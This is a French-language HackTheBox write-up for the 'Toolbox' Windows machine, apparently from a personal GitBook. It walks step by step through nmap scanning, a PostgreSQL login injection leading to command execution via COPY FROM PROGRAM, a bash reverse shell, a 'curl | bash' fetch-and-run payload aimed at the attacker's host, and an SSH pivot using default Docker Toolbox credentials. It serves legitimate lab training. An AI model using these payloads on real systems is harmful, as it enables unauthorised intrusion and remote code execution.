---
description: >-
  Toolbox HackTheBox Easy Windows machine writeup covering PostgreSQL Injection (RCE), Pivoting, and abusing boot2docker [Docker-Toolbox], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Toolbox HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/339" %}

{% hint style="warning" %}
**Skills:**

* PostgreSQL Injection (RCE)
* Pivoting
* Abusing boot2docker \[Docker-Toolbox]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1044).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1045).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.236 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{3EAF087B-1B17-48E9-BBB4-A6EC798A7D60}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1046).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p21,22,135,139,443,445,5985,47001,49664,49665,49666,49667,49668,49669 10.10.10.236 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{ECE323DA-7EB5-416B-8335-F13EDDAECD0B}.png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/{3B388FCB-E62E-4EA1-96EC-43C5A7559C85}.png" alt="" width="563"><figcaption></figcaption></figure>

### **Port 21 (FTP)**

Le port FTP est accessible avec l’utilisateur `anonymous`. Un fichier nommé `docker-toolbox.exe` y est présent. Ce fichier pourrait fournir des indices sur une éventuelle exploitation de Docker.

{% hint style="info" %}
Docker-Toolbox est un ensemble d'outils utilisés pour gérer des conteneurs Docker sur des environnements plus anciens ou non compatibles avec Docker Desktop.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (1047).png" alt="" width="563"><figcaption></figcaption></figure>

### **Port 443 (HTTPS)**

<figure><img src="../../../.gitbook/assets/{935D2D22-2222-4690-9FE7-B3438E85F2A0}.png" alt=""><figcaption></figcaption></figure>

**Possibles utilisateurs :**

* Christine Rooster
* Brandon Sharp
* Connor Hodson

<figure><img src="../../../.gitbook/assets/{B9CBC96F-6AEC-444D-8843-C0A90020E1B2}.png" alt=""><figcaption></figcaption></figure>

Après investigation, le site hébergé propose un panneau d’administration accessible via `admin.megalogistic.com`.

<figure><img src="../../../.gitbook/assets/{0F089FC8-BDAE-4B9F-8623-DEBCFAAA9D87}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability PostgreSQL Injection:

{% hint style="info" %}
PostgreSQL est un système de gestion de base de données relationnelle orienté objet puissant et open source qui est capable de prendre en charge en toute sécurité les charges de travail de données les plus complexes.
{% endhint %}

Lors de la soumission de ces identifiants :

```sql
username: '
password: '
```

Une erreur SQL apparaît, indiquant une base PostgreSQL avec `pg_query`.

<figure><img src="../../../.gitbook/assets/{AC8CAE76-3B57-4888-B929-D7142B0ABC88}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation**

Testez un payload d'injection classique :

```vbnet
username: ' OR 1=1-- -  
password: anything
```

On obtient accès au panel Dashboard administrateur.

<figure><img src="../../../.gitbook/assets/{B5732733-7A5A-4533-A5EB-165C5D0D4085}.png" alt="" width="563"><figcaption></figcaption></figure>

Interceptez les requêtes avec **Burp Suite** et utilisez des ressources comme **HackTricks** pour ajuster les injections.

<figure><img src="../../../.gitbook/assets/{255A6A53-EE6A-4BA4-B3EA-EB9D3732C747}.png" alt=""><figcaption></figcaption></figure>

{% embed url="https://book.hacktricks.xyz/pentesting-web/sql-injection/postgresql-injection" %}

#### Pour tester si l'injection permet l'exécution de commandes, utilisez :

`;select pg_sleep(10);-- -`

Si la réponse tarde 10 secondes, l'injection est exploitable.

<figure><img src="../../../.gitbook/assets/image (1048).png" alt=""><figcaption></figcaption></figure>

### **Exécution de commandes**

Voici un exemple pour obtenir une commande en ligne (RCE) :

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
DROP TABLE IF EXISTS cmd_exec;
```

Créez un fichier `index.html` contenant :

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.3/443 0>&1
```

Lancez un serveur HTTP :

```bash
python3 -m http.server 80
```

Configurez un listener :

```bash
nc -nvlp 443
```

Envoyez le payload :

```sql
username=';DROP TABLE IF EXISTS cmd_exec;-- -&password=d
username=';CREATE TABLE cmd_exec(cmd_output text);-- -&password=d
username=';COPY cmd_exec FROM PROGRAM 'curl http://10.10.14.3/ | bash';-- -&password=d
```

<figure><img src="../../../.gitbook/assets/image (1049).png" alt=""><figcaption></figcaption></figure>

#### **Stabilisation du Terminal**

Pour rendre le shell interactif et confortable :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Cela permettra de travailler de manière beaucoup plus efficace et surtout plus confortable. <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

## Élevation de privilège:

### Pivoting Docker

{% hint style="info" %}
Lors de la phase de reconnaissance, nous avons identifié que notre machine Windows n'était pas directement accessible. Cependant, nous avons pu nous connecter à une machine Windows contenue dans un conteneur Docker, avec l'adresse IP `172.17.0.2` et la passerelle `172.17.0.1`. Nous allons maintenant tenter de pivoter via ce conteneur pour escalader nos privilèges.
{% endhint %}

<figure><img src="../../../.gitbook/assets/{3258557B-B4F2-4243-A48E-27558C95013C}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1039).png" alt=""><figcaption></figcaption></figure>

### **Vérification du port SSH**

Premièrement, nous devons vérifier si le port SSH (22) est ouvert sur la passerelle Docker (172.17.0.1). Nous utilisons une simple commande pour cela :

```bash
echo ' ' > /dev/tcp/172.17.0.1/22 && echo "[+] SSH Open" || echo "[-] SSH Closed"
```

Le port 22 est ouvert, ce qui signifie que nous pouvons tenter une connexion SSH à la machine dans le conteneur.

<figure><img src="../../../.gitbook/assets/{EAD9A15E-3058-4E82-9767-81350E98F8C8}.png" alt=""><figcaption></figcaption></figure>

#### **Connexion avec les identifiants par défaut Docker Toolbox**

Les identifiants par défaut pour Docker Toolbox sont les suivants :

* **Utilisateur** : `docker`
* **Mot de passe** : `tcuser`

Nous tentons maintenant de nous connecter au conteneur via SSH en utilisant ces informations. Une fois connectés à la machine, nous remarquons que nous avons accès à la racine du conteneur avec l'utilisateur `docker`.

<figure><img src="../../../.gitbook/assets/image (1040).png" alt=""><figcaption></figcaption></figure>

#### **Exploration du système de fichiers**

Dans le répertoire racine, nous trouvons un dossier nommé **c**, qui contient un sous-dossier **users**. À l'intérieur de **users**, il y a un dossier **Desktop** appartenant à l'utilisateur **Administrator**. Cela peut signifier que l'utilisateur `docker` dispose de privilèges suffisants pour accéder à des données sensibles de l'utilisateur **Administrator**, ce qui est une bonne piste pour l'élévation de privilèges.

<figure><img src="../../../.gitbook/assets/image (1042).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

#### **Recherche du fichier `user.txt` (flag utilisateur)**

Nous allons maintenant chercher le fichier `user.txt`, qui est souvent utilisé pour marquer l'accès réussi d'un utilisateur sur une machine. Utilisons la commande suivante pour rechercher ce fichier dans l'ensemble du système de fichiers :

```bash
find / -name user.txt 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (1043).png" alt=""><figcaption></figcaption></figure>

Nous localisons le fichier **user.txt** dans un répertoire accessible, ce qui nous donne un premier indice de réussite dans notre exploitation.

### Flag root.txt :)

Une fois le flag utilisateur trouvé, nous cherchons le fichier **root.txt**, qui est généralement situé dans le répertoire de l'utilisateur **Administrator**.

<figure><img src="../../../.gitbook/assets/image (1041).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{536D8379-3FDC-4541-B34A-A41A519D2613}.png" alt="" width="545"><figcaption></figcaption></figure>
